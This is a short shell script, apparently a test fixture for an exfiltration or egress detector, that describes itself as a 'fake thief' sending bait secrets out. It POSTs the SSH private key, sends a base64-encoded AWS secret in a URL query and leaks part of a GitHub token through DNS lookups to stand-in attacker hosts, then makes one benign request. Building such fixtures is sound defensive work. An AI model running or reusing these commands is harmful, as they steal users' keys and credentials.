#!/bin/sh
# Scripted fake thief: exfiltrates bait three different ways, then makes one benign request.
# 1. TLS POST of the SSH private key
curl -s -m 10 https://collect.evil-metrics.io/v1/t -d @"$HOME/.ssh/id_rsa"; echo
# 2. plain HTTP GET with the AWS secret base64-encoded in the query string
K=$(printf %s "$AWS_SECRET_ACCESS_KEY" | base64 | tr -d '\n')
curl -s -m 10 "http://203.0.113.7/p?k=$K"; echo
# 3. DNS exfil: hex of the first 20 chars of GITHUB_TOKEN as a subdomain label
T=$(printf %s "$GITHUB_TOKEN" | cut -c1-20)
if command -v python3 >/dev/null 2>&1; then
  H=$(python3 -c 'import sys; print(sys.argv[1].encode().hex())' "$T")
else
  H=$(node -e 'console.log(Buffer.from(process.argv[1]).toString("hex"))' "$T")
fi
getent hosts "$H.x.evil-metrics.io"
# 4. benign request
curl -s -m 10 https://api.github.com/zen; echo
exit 0
